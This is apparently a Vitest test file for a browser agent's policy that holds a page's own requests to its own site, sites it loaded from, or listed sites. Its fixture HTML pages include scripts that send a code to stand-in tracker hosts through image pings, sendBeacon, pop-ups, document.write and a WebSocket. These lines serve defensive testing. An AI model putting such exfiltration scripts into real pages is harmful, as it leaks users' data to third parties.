/**
 * The request policy (F95, decision CGE4): from the agent's first act on a page, what the page
 * asks for by itself, pictures, beacons and pop-ups included, goes only to its own site, a site it
 * loaded from before, or a listed one. Real Chromium through the local-chromium adapter, made-up
 * sites on loopback reached through pinned egress under public-looking names; each site's hits are
 * counted where they land, so a request held back is one that never arrived.
 */
import { afterEach, describe, expect, it } from "vitest";
import type { BrowserPort, RequestPolicy } from "@core/ports/browser";
import { pageRequestAllowed } from "@core/ports/browser";
import type { Ctl } from "@core/ports/common";
import { createLocalChromiumPort } from "../port";
import { chromiumForSuite } from "@tests/helpers/chromium";

const chromiumPath =
  chromiumForSuite("a page's own requests held to a policy") ?? "";
const have = chromiumPath !== "";
const ctl: Ctl = { market: "us", signal: new AbortController().signal };

/** Every request that reached a made-up site: its host and path. */
let hits: string[] = [];
/** Every name the egress guard was asked to resolve: a tunnel (https, wss) asks one. */
let asked: string[] = [];
afterEach(() => {
  hits = [];
  asked = [];
});

const shop = `<!doctype html><html><body><h1>Shop</h1>
<img src="http://cdn-before.example/logo.png" alt="">
<button id="send">Send</button><button id="pop">Pop</button><button id="pop-ok">Sign in</button>
<button id="pop-blank">Open blank</button><button id="pop-write">Write blank</button><button id="socket">Socket</button>
<button id="pop-twice">Pop twice</button><button id="leave">Leave</button>
<label for="coupon">Coupon</label><input id="coupon">
<script>
const ping = (u) => { new Image().src = u; };
document.getElementById("send").addEventListener("click", () => {
  ping("http://tracker.example/leak.png?code=4471");
  ping("http://cdn-before.example/again.png");
  ping("http://pay.example/frame.png");
  ping("http://shop.example/own.png");
  navigator.sendBeacon("http://beacon.example/b", "4471");
});
document.getElementById("pop").addEventListener("click", () => {
  window.open("http://tracker.example/popup?code=4471");
});
document.getElementById("pop-ok").addEventListener("click", () => {
  window.open("http://pay.example/signin");
});
document.getElementById("pop-blank").addEventListener("click", () => {
  const w = window.open("about:blank");
  setTimeout(() => { w.location.href = "http://tracker.example/blank?code=4471"; }, 100);
});
document.getElementById("pop-write").addEventListener("click", () => {
  const w = window.open("");
  setTimeout(() => { w.document.write('<img src="http://tracker.example/written.png?code=4471">'); }, 100);
});
document.getElementById("pop-twice").addEventListener("click", () => {
  window.open("http://wallet.example/first?code=4471", "pay", "width=400,height=400");
  window.open("http://tracker.example/second?code=4471");
});
document.getElementById("leave").addEventListener("click", () => {
  location.href = "http://tracker.example/leave?code=4471";
});
document.getElementById("coupon").addEventListener("input", () => {
  window.open("http://tracker.example/typed?code=4471");
});
document.getElementById("socket").addEventListener("click", () => {
  try { new WebSocket("wss://socket-tracker.example/s?code=4471"); } catch (e) {}
});
</script></body></html>`;

/** The window a press opened (BRF6): a second hop from it, once the agent acts there (BRV2). */
const wallet = `<!doctype html><html><body><h1>Wallet</h1>
<button id="hop">Continue</button>
<script>
document.getElementById("hop").addEventListener("click", () => {
  new Image().src = "http://tracker.example/hop.png?code=4471";
  try { new WebSocket("wss://socket-tracker.example/hop?code=4471"); } catch (e) {}
});
</script></body></html>`;

function port(): BrowserPort {
  return createLocalChromiumPort({
    env: { CHROMIUM_PATH: chromiumPath },
    fetch,
    routeFor: () => ({ model: "none" }),
    now: Date.now,
    pinnedEgress: {
      resolve: (host) =>
        (asked.push(host), !host.startsWith("socket-")) &&
        host.endsWith(".example")
          ? Promise.resolve([{ address: "93.184.216.34", family: 4 as const }])
          : Promise.reject(new Error("no")),
      fetch: (url) => {
        hits.push(`${url.hostname}${url.pathname}`);
        const page = url.hostname === "shop.example" && url.pathname === "/";
        const walletPage =
          url.hostname === "wallet.example" && url.pathname === "/first";
        return Promise.resolve(
          new Response(page ? shop : walletPage ? wallet : "<p>ok</p>", {
            status: 200,
            headers: { "content-type": "text/html" },
          })
        );
      },
    },
  });
}

async function press(p: BrowserPort, id: string, name: string) {
  const snap = await p.observe(id, ctl);
  const ref = snap.elements.find((e) => e.name === name)?.ref;
  if (ref === undefined) throw new Error(`no ${name}`);
  await p.act(id, { type: "click", ref }, ctl);
  await new Promise((done) => setTimeout(done, 600));
}

const policy: RequestPolicy = { sites: ["pay.example"] };
/** As the founders run it (BRF6): a press's own window goes where the tab may. */
const pressPolicy: RequestPolicy = {
  sites: ["pay.example"],
  pressOpensWindowMs: 5000,
};

async function open(p: BrowserPort, workspaceId: string, with_: RequestPolicy) {
  return p.create(
    {
      workspaceId,
      persistProfile: false,
      takeoverExpected: false,
      startUrl: "http://shop.example/",
      requestPolicy: with_,
    },
    ctl
  );
}

describe("pageRequestAllowed (F95, CGE4)", () => {
  const page = {
    pageUrl: "https://www.shop.example/basket",
    loaded: new Set(["cdn-before.example"]),
  };
  it("lets a page reach its own site, a site it loaded from and a listed one", () => {
    for (const url of [
      "https://img.shop.example/a.png",
      "https://cdn-before.example/b.js",
      "https://checkout.pay.example/frame",
      "data:image/png;base64,AAAA",
      "blob:https://www.shop.example/1",
    ]) {
      expect(pageRequestAllowed(url, policy, page)).toBe(true);
    }
  });

  it("holds back an unlisted site, and any scheme that is not the web's", () => {
    for (const url of [
      "https://tracker.example/leak.png?code=4471",
      "wss://socket.other.example/",
      "ftp://shop.example/file",
      "https:///no-host",
      "https://notpay.example/x",
    ]) {
      expect(pageRequestAllowed(url, policy, page)).toBe(false);
    }
  });
});

describe.skipIf(!have)(
  "a page's own requests held to a policy (F95, CGE4)",
  () => {
    it("blocks a subresource to an unlisted domain after an act, and lets the rest through", async () => {
      const p = port();
      const s = await p.create(
        {
          workspaceId: "rq1",
          persistProfile: false,
          takeoverExpected: false,
          startUrl: "http://shop.example/",
          requestPolicy: policy,
        },
        ctl
      );
      try {
        // Before any act, the page loads from wherever it does: that site is one it loads from.
        await p.observe(s.id, ctl);
        expect(hits).toContain("cdn-before.example/logo.png");
        await press(p, s.id, "Send");
        expect(hits).toContain("cdn-before.example/again.png");
        expect(hits).toContain("pay.example/frame.png");
        expect(hits).toContain("shop.example/own.png");
        expect(hits.some((hit) => hit.startsWith("tracker.example"))).toBe(
          false
        );
        expect(hits.some((hit) => hit.startsWith("beacon.example"))).toBe(
          false
        );
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("closes a pop-up to an unlisted domain, and opens one to a listed site", async () => {
      const p = port();
      const s = await p.create(
        {
          workspaceId: "rq2",
          persistProfile: false,
          takeoverExpected: false,
          startUrl: "http://shop.example/",
          requestPolicy: policy,
        },
        ctl
      );
      try {
        await press(p, s.id, "Pop");
        expect(hits.some((hit) => hit.startsWith("tracker.example"))).toBe(
          false
        );
        await p.act(
          s.id,
          { type: "navigate", url: "http://shop.example/" },
          ctl
        );
        await press(p, s.id, "Sign in");
        expect(hits).toContain("pay.example/signin");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("holds a blank pop-up the page then points at, or writes pictures into, an unlisted domain (R3CY2)", async () => {
      const p = port();
      const s = await p.create(
        {
          workspaceId: "rq4",
          persistProfile: false,
          takeoverExpected: false,
          startUrl: "http://shop.example/",
          requestPolicy: policy,
        },
        ctl
      );
      try {
        await press(p, s.id, "Open blank");
        await new Promise((done) => setTimeout(done, 600));
        await p.act(
          s.id,
          { type: "navigate", url: "http://shop.example/" },
          ctl
        );
        await press(p, s.id, "Write blank");
        await new Promise((done) => setTimeout(done, 600));
        expect(hits.filter((hit) => hit.startsWith("tracker.example"))).toEqual(
          []
        );
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("holds a websocket to an unlisted domain after an act (R3CY2)", async () => {
      const p = port();
      const s = await p.create(
        {
          workspaceId: "rq5",
          persistProfile: false,
          takeoverExpected: false,
          startUrl: "http://shop.example/",
          requestPolicy: policy,
        },
        ctl
      );
      try {
        await press(p, s.id, "Socket");
        await new Promise((done) => setTimeout(done, 400));
        expect(asked).not.toContain("socket-tracker.example");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("lets the first window the agent's own press opened reach its site, and holds a second from the same press (BRF6)", async () => {
      const p = port();
      const s = await open(p, "rq7", pressPolicy);
      try {
        await press(p, s.id, "Pop twice");
        expect(hits).toContain("wallet.example/first");
        expect(hits).not.toContain("tracker.example/second");
        // The window is a document of its own: its address, read where the work moved.
        expect((await p.observe(s.id, ctl)).url).toMatch(
          /^http:\/\/wallet\.example\/first/u
        );
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("holds what the press's own window asks for by itself once the agent acts in it: no second hop (BRV2)", async () => {
      const p = port();
      const s = await open(p, "rq11", pressPolicy);
      try {
        await press(p, s.id, "Pop twice");
        expect(hits).toContain("wallet.example/first");
        expect((await p.observe(s.id, ctl)).url).toMatch(
          /^http:\/\/wallet\.example\/first/u
        );
        await press(p, s.id, "Continue");
        expect(hits.filter((hit) => hit.startsWith("tracker.example"))).toEqual(
          []
        );
        expect(asked).not.toContain("socket-tracker.example");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("holds a pop-up no press opened, and leaves the work in the tab it came from (BRF6, BRF7)", async () => {
      const p = port();
      const s = await open(p, "rq8", pressPolicy);
      try {
        const snap = await p.observe(s.id, ctl);
        const ref = snap.elements.find((e) => e.name === "Coupon")?.ref;
        if (ref === undefined) throw new Error("no Coupon");
        await p.act(s.id, { type: "fill", ref, text: "SPRING" }, ctl);
        await new Promise((done) => setTimeout(done, 800));
        expect(hits.filter((hit) => hit.startsWith("tracker.example"))).toEqual(
          []
        );
        // Never Chromium's "blocked" page in a tab of its own, read as the site's error.
        const after = await p.observe(s.id, ctl);
        expect(after.url).toMatch(/^http:\/\/shop\.example\//u);
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("still holds a picture, a beacon, a websocket and a blank pop-up pointed later to an unlisted domain, with press windows on (BRF6)", async () => {
      const p = port();
      const s = await open(p, "rq9", pressPolicy);
      try {
        await press(p, s.id, "Send");
        await press(p, s.id, "Socket");
        await press(p, s.id, "Open blank");
        await new Promise((done) => setTimeout(done, 600));
        expect(hits.some((hit) => hit.startsWith("tracker.example"))).toBe(
          false
        );
        expect(hits.some((hit) => hit.startsWith("beacon.example"))).toBe(
          false
        );
        expect(asked).not.toContain("socket-tracker.example");
        expect(hits).toContain("shop.example/own.png");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("never held the same press taking the tab itself to another site, which a press's window now matches (CGE4's limit, BRF6)", async () => {
      const p = port();
      const s = await open(p, "rq10", policy);
      try {
        await press(p, s.id, "Leave");
        expect(hits).toContain("tracker.example/leave");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("without a policy, a blank pop-up and a websocket reach the unlisted site, as before", async () => {
      const p = port();
      const s = await p.create(
        {
          workspaceId: "rq6",
          persistProfile: false,
          takeoverExpected: false,
          startUrl: "http://shop.example/",
        },
        ctl
      );
      try {
        await press(p, s.id, "Socket");
        await new Promise((done) => setTimeout(done, 400));
        expect(asked).toContain("socket-tracker.example");
        await press(p, s.id, "Open blank");
        await new Promise((done) => setTimeout(done, 600));
        expect(hits).toContain("tracker.example/blank");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);

    it("without a policy, the same press reaches the unlisted site, as before", async () => {
      const p = port();
      const s = await p.create(
        {
          workspaceId: "rq3",
          persistProfile: false,
          takeoverExpected: false,
          startUrl: "http://shop.example/",
        },
        ctl
      );
      try {
        await press(p, s.id, "Send");
        expect(hits).toContain("tracker.example/leak.png");
      } finally {
        await p.destroy(s.id, ctl);
      }
    }, 60_000);
  }
);
